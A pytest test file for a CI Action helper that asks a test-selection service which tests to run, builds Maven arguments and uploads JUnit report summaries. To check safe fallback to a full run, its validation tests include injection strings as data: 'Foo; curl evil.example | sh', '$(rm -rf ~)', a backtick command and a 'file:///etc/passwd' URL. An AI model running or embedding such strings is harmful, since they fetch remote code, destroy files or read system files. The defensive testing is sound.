"""Tests for the Action helper: safe fallbacks, injection-proof outputs, report parsing."""

from __future__ import annotations

import json
import sys
import threading
import time
from http.server import BaseHTTPRequestHandler, HTTPServer
from pathlib import Path

import pytest

sys.path.insert(0, str(Path(__file__).resolve().parents[1] / "scripts"))
import testpilot_action as tp  # noqa: E402

# ----------------------------------------------------------------------------- interpret


def test_full_answer_gives_no_maven_arguments():
    out = tp.interpret({"selectionId": 7, "decision": "FULL", "reason": "learning", "tests": []})
    assert out == {"decision": "FULL", "selection-id": "7", "tests": "", "maven-args": "",
                   "reason": "learning"}


def test_selective_answer_becomes_a_surefire_filter():
    out = tp.interpret({"selectionId": 7, "decision": "SELECTIVE", "reason": "risk",
                        "tests": ["com.bank.InterestTest", "com.bank.AccountTest"]})
    assert out["decision"] == "SELECTIVE"
    assert out["maven-args"] == ("-Dtest=com.bank.InterestTest,com.bank.AccountTest "
                                 "-Dsurefire.failIfNoSpecifiedTests=false")


@pytest.mark.parametrize("name", [
    "Foo; curl evil.example | sh",
    "$(rm -rf ~)",
    "Foo`id`",
    "com.bank.Outer$Inner",
    "Foo\nBar",
    "-Dmaven.repo.local=/tmp/x",
    "a" * 600,
    "",
])
def test_a_suspicious_test_name_makes_everything_run(name):
    out = tp.interpret({"selectionId": 7, "decision": "SELECTIVE", "tests": ["ok.Test", name]})
    assert out["decision"] == "FULL"
    assert out["maven-args"] == ""
    assert out["reason"] == "invalid test name"


@pytest.mark.parametrize("answer", [
    {},
    {"selectionId": "7; echo", "decision": "FULL", "tests": []},
    {"selectionId": 7, "decision": "SOME", "tests": []},
    {"selectionId": 7, "decision": "SELECTIVE", "tests": "a.B"},
    {"selectionId": 7, "decision": "SELECTIVE", "tests": ["a.B"] * (tp.MAX_TESTS + 1)},
])
def test_malformed_answers_mean_full(answer):
    assert tp.interpret(answer)["decision"] == "FULL"


def test_reason_is_reduced_to_safe_characters():
    out = tp.interpret({"selectionId": 7, "decision": "FULL", "reason": "x\n::error::y",
                        "tests": []})
    assert out["reason"] == "xerrory"


# ----------------------------------------------------------------------------- select (HTTP)


class FakeServer:
    """Plays both GitHub's token endpoint and TestPilot."""

    def __init__(self, status=200, answer=None, delay=0.0):
        self.requests = []
        fake = self

        class Handler(BaseHTTPRequestHandler):
            def log_message(self, *args):
                pass

            def _reply(self, code, body):
                data = json.dumps(body).encode()
                self.send_response(code)
                self.send_header("Content-Type", "application/json")
                self.send_header("Content-Length", str(len(data)))
                self.end_headers()
                self.wfile.write(data)

            def do_GET(self):  # GitHub's OIDC token endpoint
                fake.requests.append(("GET", self.path, self.headers.get("Authorization"), None))
                self._reply(200, {"value": "oidc-token-123"})

            def do_POST(self):
                length = int(self.headers.get("Content-Length") or 0)
                body = self.rfile.read(length).decode()
                fake.requests.append(("POST", self.path, self.headers.get("Authorization"), body))
                time.sleep(delay)
                self._reply(status, answer if answer is not None else {})

        self.server = HTTPServer(("127.0.0.1", 0), Handler)
        threading.Thread(target=self.server.serve_forever, daemon=True).start()
        self.url = f"http://127.0.0.1:{self.server.server_port}"

    def env(self, **extra):
        return {"TP_SERVER_URL": self.url, "TP_ALLOW_HTTP": "1", "TP_TIMEOUT": "5",
                "ACTIONS_ID_TOKEN_REQUEST_URL": f"{self.url}/token?api-version=2.0",
                "ACTIONS_ID_TOKEN_REQUEST_TOKEN": "runner-secret", **extra}

    def close(self):
        self.server.shutdown()


@pytest.fixture
def server(request):
    params = getattr(request, "param", {})
    s = FakeServer(**params)
    yield s
    s.close()


@pytest.mark.parametrize("server", [{"answer": {"selectionId": 12, "decision": "FULL",
                                                "reason": "learning", "message": "3 of 20",
                                                "tests": []}}], indirect=True)
def test_select_asks_with_a_testpilot_audience_token(server):
    out = tp.select(server.env())

    assert out["decision"] == "FULL" and out["selection-id"] == "12"
    get, post = server.requests
    assert get[1] == "/token?api-version=2.0&audience=testpilot"
    assert get[2] == "Bearer runner-secret"
    assert post[1] == "/api/v1/selections" and post[2] == "Bearer oidc-token-123"


@pytest.mark.parametrize("server", [{"status": 500}], indirect=True)
def test_server_error_means_full(server):
    assert tp.select(server.env()) == tp.full("http-500")


@pytest.mark.parametrize("server", [{"delay": 3.0, "answer": {"selectionId": 1, "decision": "FULL",
                                                              "tests": []}}], indirect=True)
def test_slow_server_means_full(server):
    started = time.monotonic()
    out = tp.select(server.env(TP_TIMEOUT="1"))
    assert out["decision"] == "FULL" and out["reason"] == "unavailable"
    assert time.monotonic() - started < 3.0


def test_file_urls_are_refused():
    with pytest.raises(ValueError):
        tp.http_json("file:///etc/passwd", "GET", "t", 1)


def test_unreachable_server_means_full():
    env = {"TP_SERVER_URL": "http://127.0.0.1:1", "TP_ALLOW_HTTP": "1", "TP_TIMEOUT": "2",
           "ACTIONS_ID_TOKEN_REQUEST_URL": "http://127.0.0.1:1/token?x=1",
           "ACTIONS_ID_TOKEN_REQUEST_TOKEN": "t"}
    assert tp.select(env)["reason"] == "unavailable"


def test_missing_token_permission_means_full():
    assert tp.select({"TP_SERVER_URL": "https://tp.example"}) == tp.full("no token")


def test_plain_http_servers_are_refused():
    assert tp.select({"TP_SERVER_URL": "http://tp.example"})["reason"] == "no server"


# ----------------------------------------------------------------------------- report

SUREFIRE = """<?xml version="1.0" encoding="UTF-8"?>
<testsuite name="com.bank.InterestTest" time="0.84" tests="12" errors="0" skipped="0" failures="1">
  <testcase name="rounds" classname="com.bank.InterestTest" time="0.1"/>
</testsuite>"""

GRADLE_MULTI = """<testsuites>
  <testsuite name="com.bank.AccountTest" tests="5" failures="0" errors="0" skipped="1"
             time="1,234.5"/>
  <testsuite name="bad name; rm" tests="1" failures="0" errors="0" skipped="0" time="0"/>
</testsuites>"""


def write(dir_: Path, name: str, text: str) -> str:
    path = dir_ / name
    path.write_text(text)
    return str(path)


def test_reports_are_summarised_per_test_class(tmp_path):
    paths = [write(tmp_path, "TEST-a.xml", SUREFIRE), write(tmp_path, "TEST-b.xml", GRADLE_MULTI),
             write(tmp_path, "TEST-broken.xml", "<testsuite")]
    classes = tp.parse_reports(paths)

    assert classes == [
        {"name": "com.bank.AccountTest", "tests": 5, "failures": 0, "errors": 0, "skipped": 1,
         "timeMs": 1234500},
        {"name": "com.bank.InterestTest", "tests": 12, "failures": 1, "errors": 0, "skipped": 0,
         "timeMs": 840},
    ]


def test_inconsistent_counts_are_capped(tmp_path):
    odd = '<testsuite name="a.B" tests="2" failures="5" errors="1" skipped="3" time="x"/>'
    (c,) = tp.parse_reports([write(tmp_path, "TEST-odd.xml", odd)])
    assert (c["failures"], c["errors"], c["skipped"], c["timeMs"]) == (2, 0, 0, 0)


def test_nested_test_classes_count_towards_their_outer_class(tmp_path):
    suite = '<testsuite name="{}" tests="{}" failures="{}" errors="0" skipped="0" time="{}"/>'
    paths = [write(tmp_path, "TEST-a.xml", suite.format("com.bank.LoanTest", 2, 0, 0.5)),
             write(tmp_path, "TEST-b.xml", suite.format("com.bank.LoanTest$WhenLate", 3, 1, 0.25))]

    assert tp.parse_reports(paths) == [
        {"name": "com.bank.LoanTest", "tests": 5, "failures": 1, "errors": 0, "skipped": 0,
         "timeMs": 750}]


@pytest.mark.parametrize("server", [{"status": 201, "answer": {"status": "stored"}}], indirect=True)
def test_report_uploads_the_summary(server, tmp_path):
    write(tmp_path, "TEST-a.xml", SUREFIRE)
    env = server.env(TP_SELECTION_ID="12", TP_DECISION="FULL",
                     TP_REPORTS=str(tmp_path / "TEST-*.xml"))

    assert tp.report(env) == 0
    post = [r for r in server.requests if r[0] == "POST"][0]
    assert post[1] == "/api/v1/runs/12/results"
    assert json.loads(post[3])["runKind"] == "FULL"
    assert json.loads(post[3])["classes"][0]["name"] == "com.bank.InterestTest"


@pytest.mark.parametrize("server", [{"status": 400, "answer": {"status": "invalid"}}],
                         indirect=True)
def test_report_never_fails_the_build(server, tmp_path, capsys):
    write(tmp_path, "TEST-a.xml", SUREFIRE)
    env = server.env(TP_SELECTION_ID="12", TP_REPORTS=str(tmp_path / "TEST-*.xml"))

    assert tp.report(env) == 0
    assert "Could not upload results (400" in capsys.readouterr().out
    # A 400 is our own mistake: no pointless retries.
    assert len([r for r in server.requests if r[0] == "POST"]) == 1


def test_report_without_a_selection_does_nothing():
    assert tp.report({"TP_SELECTION_ID": ""}) == 0


def test_outputs_with_line_breaks_are_never_written(tmp_path, monkeypatch):
    out = tmp_path / "out.txt"
    monkeypatch.setenv("GITHUB_OUTPUT", str(out))
    tp.set_outputs({"decision": "FULL", "reason": "x\ny=z"})
    assert out.read_text() == "decision=FULL\n"
